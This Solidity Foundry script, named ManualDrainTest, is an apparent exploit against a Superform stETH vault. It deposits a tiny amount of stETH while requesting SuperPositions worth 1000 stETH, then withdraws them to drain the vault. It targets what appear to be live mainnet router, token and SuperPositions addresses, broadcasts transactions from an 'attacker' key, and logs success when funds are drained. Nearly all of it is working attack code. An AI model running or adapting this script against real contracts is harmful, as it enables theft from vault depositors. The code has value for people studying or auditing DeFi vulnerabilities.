// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";
import "exploit_current/src/ERC1155Receiver.sol";

/**
 * @title ManualDrainTest
 * @notice Manually test draining the stETH vault by depositing and withdrawing
 */
contract ManualDrainTest is Script {
    // Target stETH vault
    uint256 constant TARGET_SUPERFORM_ID = 6277101737415753303494463254943603386773776006977025261621;

    function run() external {
        uint256 privateKey = 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80;
        address attacker = vm.addr(privateKey);

        console.log("=== MANUAL STETH VAULT DRAIN TEST ===");
        console.log("Target Superform ID:", TARGET_SUPERFORM_ID);
        console.log("Attacker:", attacker);

        // Check initial balance
        uint256 initialStEth = getStEthBalance(attacker);
        console.log("Initial stETH balance:", initialStEth / 1e18, "stETH");

        vm.startBroadcast(privateKey);

        // Deploy a receiver contract for SuperPositions (ERC1155)
        ERC1155Receiver receiver = new ERC1155Receiver();
        console.log("SuperPosition receiver deployed:", address(receiver));

        // Deposit a small amount of stETH into the target vault
        uint256 depositAmount = 0.001 ether; // 0.001 stETH

        console.log("Depositing stETH into target vault...");

        // Approve router
        IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84).approve(0xa195608C2306A26f727d5199D5A382a4508308DA, depositAmount);

        // Build deposit request
        uint256[] memory superformIds = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        uint256[] memory outputAmounts = new uint256[](1);
        uint256[] memory maxSlippages = new uint256[](1);
        bool[] memory hasDstSwaps = new bool[](1);
        bool[] memory retain4626s = new bool[](1);

        superformIds[0] = TARGET_SUPERFORM_ID;
        amounts[0] = depositAmount;
        // Try to get SuperPositions for a much larger amount - this is the exploit
        outputAmounts[0] = 1000 ether; // Request SuperPositions for 1000 stETH
        maxSlippages[0] = 10000;
        hasDstSwaps[0] = false;
        retain4626s[0] = false;

        LiqRequest memory liqRequest = LiqRequest({
            txData: "",
            token: 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84, // stETH
            interimToken: address(0),
            bridgeId: 0,
            liqDstChainId: 0,
            nativeAmount: 0
        });

        LiqRequest[] memory liqRequests = new LiqRequest[](1);
        liqRequests[0] = liqRequest;

        MultiVaultSFData memory superformData = MultiVaultSFData({
            superformIds: superformIds,
            amounts: amounts,
            outputAmounts: outputAmounts,
            maxSlippages: maxSlippages,
            liqRequests: liqRequests,
            permit2data: "",
            hasDstSwaps: hasDstSwaps,
            retain4626s: retain4626s,
            receiverAddress: attacker,  // stETH goes to attacker (ERC20)
            receiverAddressSP: address(receiver),  // SuperPositions go to receiver contract (ERC1155)
            extraFormData: ""
        });

        SingleDirectMultiVaultStateReq memory req = SingleDirectMultiVaultStateReq({
            superformData: superformData
        });

        // Execute deposit
        IRouter(0xa195608C2306A26f727d5199D5A382a4508308DA).singleDirectMultiVaultDeposit(req);

        // Check SuperPositions received by receiver contract
        uint256 spBalance = ISuperPositions(0x01dF6fb6a28a89d6bFa53b2b3F20644AbF417678).balanceOf(address(receiver), TARGET_SUPERFORM_ID);
        console.log("SuperPositions received by receiver contract:", spBalance);

        // Now try to withdraw them all
        if (spBalance > 0) {
            console.log("Withdrawing all SuperPositions...");

            // Approve router to burn SuperPositions from receiver contract
            vm.stopBroadcast();
            vm.startPrank(address(receiver));
            ISuperPositions(0x01dF6fb6a28a89d6bFa53b2b3F20644AbF417678).setApprovalForAll(0xa195608C2306A26f727d5199D5A382a4508308DA, true);
            vm.stopPrank();
            vm.startBroadcast(privateKey);

            // Build withdrawal request
            amounts[0] = spBalance;
            outputAmounts[0] = spBalance;

            SingleDirectMultiVaultStateReq memory withdrawReq = SingleDirectMultiVaultStateReq({
                superformData: superformData
            });

            // Execute withdrawal
            IRouter(0xa195608C2306A26f727d5199D5A382a4508308DA).singleDirectMultiVaultWithdraw(withdrawReq);

            console.log("Withdrawal completed");
        }

        vm.stopBroadcast();

        // Check final balance
        uint256 finalStEth = getStEthBalance(attacker);
        console.log("Final stETH balance:", finalStEth / 1e18, "stETH");
        console.log("stETH gained:", finalStEth - initialStEth, "wei");

        if (finalStEth > initialStEth) {
            console.log("SUCCESS: Drained stETH from the vault!");
        } else {
            console.log("No additional stETH drained");
        }
    }

    function getStEthBalance(address user) internal view returns (uint256) {
        return IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84).balanceOf(user);
    }
}

// Interfaces
interface IRouter {
    function singleDirectMultiVaultDeposit(SingleDirectMultiVaultStateReq memory) external payable;
    function singleDirectMultiVaultWithdraw(SingleDirectMultiVaultStateReq memory) external payable;
}

interface ISuperPositions {
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function setApprovalForAll(address operator, bool approved) external;
}

interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

// Structs
struct LiqRequest {
    bytes txData;
    address token;
    address interimToken;
    uint8 bridgeId;
    uint64 liqDstChainId;
    uint256 nativeAmount;
}

struct MultiVaultSFData {
    uint256[] superformIds;
    uint256[] amounts;
    uint256[] outputAmounts;
    uint256[] maxSlippages;
    LiqRequest[] liqRequests;
    bytes permit2data;
    bool[] hasDstSwaps;
    bool[] retain4626s;
    address receiverAddress;
    address receiverAddressSP;
    bytes extraFormData;
}

struct SingleDirectMultiVaultStateReq {
    MultiVaultSFData superformData;
}